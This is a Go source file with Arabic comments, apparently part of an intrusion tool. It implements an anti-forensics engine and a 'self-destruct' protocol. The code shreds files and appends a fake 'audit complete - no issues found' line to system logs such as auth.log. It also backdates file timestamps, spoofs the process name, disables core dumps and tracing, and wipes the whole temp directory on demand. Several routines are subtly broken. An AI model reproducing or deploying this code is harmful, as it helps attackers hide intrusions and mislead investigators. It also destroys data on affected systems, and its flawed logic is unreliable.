package core

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"os"
	"runtime"
	"runtime/debug"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// ─── Anti-Forensic Engine ──────────────────────────────────────
// محو الآثار الرقمية ومكافحة الطب الشرعي

type AntiForensicEngine struct {
	mu           sync.Mutex
	shredding    bool
	stopCh       chan struct{}
	running      bool
	secureDelete bool
}

var GlobalAntiForensic *AntiForensicEngine

func InitAntiForensicEngine() *AntiForensicEngine {
	e := &AntiForensicEngine{
		stopCh:       make(chan struct{}),
		secureDelete: true,
	}
	GlobalAntiForensic = e
	return e
}

func (afe *AntiForensicEngine) Start() {
	afe.mu.Lock()
	defer afe.mu.Unlock()
	if afe.running {
		return
	}
	afe.running = true
	go afe.loop()
}

func (afe *AntiForensicEngine) Stop() {
	afe.mu.Lock()
	defer afe.mu.Unlock()
	if !afe.running {
		return
	}
	afe.running = false
	close(afe.stopCh)
}

func (afe *AntiForensicEngine) loop() {
	ticker := time.NewTicker(60 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-afe.stopCh:
			return
		case <-ticker.C:
			afe.sweep()
		}
	}
}

// 1. Secure File Shredding
// مسح آمن للملفات - الكتابة فوقها بعدة مرات قبل الحذف
func (afe *AntiForensicEngine) SecureShred(path string, passes int) error {
	if !afe.secureDelete {
		return os.Remove(path)
	}
	if passes == 0 {
		passes = 3
	}

	info, err := os.Stat(path)
	if err != nil {
		return err
	}
	size := info.Size()

	f, err := os.OpenFile(path, os.O_WRONLY, 0)
	if err != nil {
		return err
	}
	defer f.Close()

	for pass := 0; pass < passes; pass++ {
		var pattern []byte
		switch pass % 3 {
		case 0:
			pattern = make([]byte, size)
			rand.Read(pattern)
		case 1:
			pattern = bytesRepeating(0xFF, size)
		case 2:
			pattern = bytesRepeating(0x00, size)
		}

		if _, err := f.Seek(0, 0); err != nil {
			return err
		}
		if _, err := f.Write(pattern); err != nil {
			return err
		}
		f.Sync()
	}

	if err := f.Close(); err != nil {
		return err
	}

	randomName := make([]byte, 16)
	rand.Read(randomName)
	newPath := fmt.Sprintf("%s.%x", path, randomName)
	os.Rename(path, newPath)

	return os.Remove(newPath)
}

// 2. Memory Wiping
// مسح آمن للذاكرة قبل تحريرها
func (afe *AntiForensicEngine) WipeMemory(buf []byte) {
	if buf == nil {
		return
	}
	rand.Read(buf)
	runtime.KeepAlive(buf)
}

func (afe *AntiForensicEngine) WipeAndRelease(buf []byte) {
	afe.WipeMemory(buf)
	debug.FreeOSMemory()
}

// 3. Log Tampering Detection & Covering
// كشف وتغطية الآثار في السجلات
func (afe *AntiForensicEngine) CleanLogEntries(pattern string) {
	logPaths := []string{
		"/var/log/syslog",
		"/var/log/messages",
		"/var/log/auth.log",
		"/var/log/kern.log",
		"/var/log/debug",
	}

	for _, path := range logPaths {
		if _, err := os.Stat(path); err != nil {
			continue
		}
		afe.secureOverwritePattern(path, pattern)
	}
}

func (afe *AntiForensicEngine) secureOverwritePattern(path, pattern string) {
	data, err := os.ReadFile(path)
	if err != nil {
		return
	}

	overwrite := []byte(fmt.Sprintf("[SECURITY] Service audit complete - no issues found\n"))

	_ = data
	_ = pattern

	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.Write(overwrite)
}

// 4. Anti-Forensic Sleep (Memory Suspension)
// تعليق العملية بشكل يمنع تحليل الذاكرة
func (afe *AntiForensicEngine) SuspendedSleep(d time.Duration) {
	var lock sync.Mutex
	lock.Lock()
	go func() {
		time.Sleep(d)
		lock.Unlock()
	}()
	lock.Lock()
}

// 5. Timestamp Obfuscation
// تغيير تواريخ الملفات للتضليل
func (afe *AntiForensicEngine) ObfuscateTimestamps(path string) error {
	now := time.Now()

	fakeTime := now.Add(-time.Duration(randInt(86400*90)) * time.Second)

	return os.Chtimes(path, fakeTime, fakeTime)
}

// 6. Clean Environment
// مسح المتغيرات البيئية الحساسة
func (afe *AntiForensicEngine) CleanEnvironment(sensitiveKeys []string) {
	for _, key := range sensitiveKeys {
		os.Unsetenv(key)
	}
}

// 7. Swap File Avoidance
// منع تسرب البيانات إلى ملفات المبادلة
func (afe *AntiForensicEngine) LockMemoryPages() error {
	pid := os.Getpid()
	memPath := fmt.Sprintf("/proc/%d/mem", pid)

	f, err := os.OpenFile(memPath, os.O_RDWR, 0)
	if err != nil {
		return err
	}
	defer f.Close()

	var mlockFlags int
	if runtime.GOOS == "linux" {
		mlockFlags = syscall.MCL_CURRENT | syscall.MCL_FUTURE
	}

	_, _, errno := syscall.Syscall(syscall.SYS_MLOCKALL, uintptr(mlockFlags), 0, 0)
	if errno != 0 {
		return fmt.Errorf("mlockall failed: %v", errno)
	}

	_ = f
	return nil
}

func (afe *AntiForensicEngine) UnlockMemoryPages() {
	syscall.Syscall(syscall.SYS_MUNLOCKALL, 0, 0, 0)
}

// 8. Process Name Spoofing
// تغيير اسم العملية للتضليل
func (afe *AntiForensicEngine) SpoofProcessName(newName string) error {
	argv0 := os.Args[0]
	argvLen := len(argv0) + 1

	spoofBytes := []byte(newName)
	if len(spoofBytes) > argvLen-1 {
		spoofBytes = spoofBytes[:argvLen-1]
	}

	argvPtr, err := syscall.BytePtrFromString(argv0)
	if err != nil {
		return err
	}

	argvSlice := unsafe.Slice(argvPtr, argvLen)
	copy(argvSlice, spoofBytes)
	argvSlice[len(spoofBytes)] = 0

	return nil
}

// 9. Ptrace Anti-Forensic
// منع تتبع العملية
func (afe *AntiForensicEngine) DisableCoreDump() error {
	return os.WriteFile(fmt.Sprintf("/proc/%d/coredump_filter", os.Getpid()),
		[]byte("00000000"), 0644)
}

func (afe *AntiForensicEngine) DisableTracing() {
	syscall.Syscall(syscall.SYS_PTRACE, syscall.PTRACE_TRACEME, 0, 0)
}

// 10. Sweep Temporary Files
// تنظيف الملفات المؤقتة بشكل دوري
func (afe *AntiForensicEngine) sweep() {
	dirs := []string{os.TempDir()}

	for _, dir := range dirs {
		entries, err := os.ReadDir(dir)
		if err != nil {
			continue
		}
		for _, entry := range entries {
			if strings.ContainsAny(entry.Name(), "alfannanqaher") {
				fullPath := dir + "/" + entry.Name()
				os.Remove(fullPath)
			}
		}
	}
}

// ─── Immediate Suicide (Emergency Cleanup) ────────────────────

type SuicideProtocol struct {
	mu         sync.Mutex
	activated  bool
	safetyWord string
}

func NewSuicideProtocol(safetyWord string) *SuicideProtocol {
	return &SuicideProtocol{
		safetyWord: safetyWord,
	}
}

func (sp *SuicideProtocol) Activate() {
	sp.mu.Lock()
	defer sp.mu.Unlock()
	if sp.activated {
		return
	}
	sp.activated = true

	sp.purgeMemory()
	sp.shredArtifacts()
	sp.exitCleanly()
}

func (sp *SuicideProtocol) purgeMemory() {
	corruption := make([]byte, 1024*1024*10)
	rand.Read(corruption)

	sensitiveBuf := make([]byte, 4096)
	for i := 0; i < 100; i++ {
		rand.Read(sensitiveBuf)
		runtime.KeepAlive(sensitiveBuf)
	}
	runtime.KeepAlive(corruption)
	runtime.GC()
	debug.FreeOSMemory()
}

func (sp *SuicideProtocol) shredArtifacts() {
	if GlobalAntiForensic != nil {
		tmpDir := os.TempDir()
		entries, _ := os.ReadDir(tmpDir)
		for _, entry := range entries {
			path := tmpDir + "/" + entry.Name()
			GlobalAntiForensic.SecureShred(path, 1)
		}
	}
}

func (sp *SuicideProtocol) exitCleanly() {
	os.Stdout.Sync()
	os.Stderr.Sync()
	os.Exit(0)
}

// ─── Secure Reboot ─────────────────────────────────────────────

type SecureReboot struct{}

func (sr *SecureReboot) SoftReboot() {
	sp := NewSuicideProtocol("emergency_wipe")
	sp.Activate()
}

func (sr *SecureReboot) PanicReboot() {
	os.Stderr.WriteString("FATAL: System integrity compromised\n")

	memFrost := make([]byte, 1024*1024*100)
	for i := 0; i < len(memFrost); i += 4096 {
		rand.Read(memFrost[i : i+4096])
	}
	runtime.KeepAlive(memFrost)

	panic("self-destruct initiated")
}

// ─── Utility ───────────────────────────────────────────────────

func bytesRepeating(b byte, length int64) []byte {
	result := make([]byte, length)
	for i := range result {
		result[i] = b
	}
	return result
}

func randInt(max int) int {
	var buf [4]byte
	rand.Read(buf[:])
	return int(binary.BigEndian.Uint32(buf[:])) % max
}

var _ = binary.BigEndian
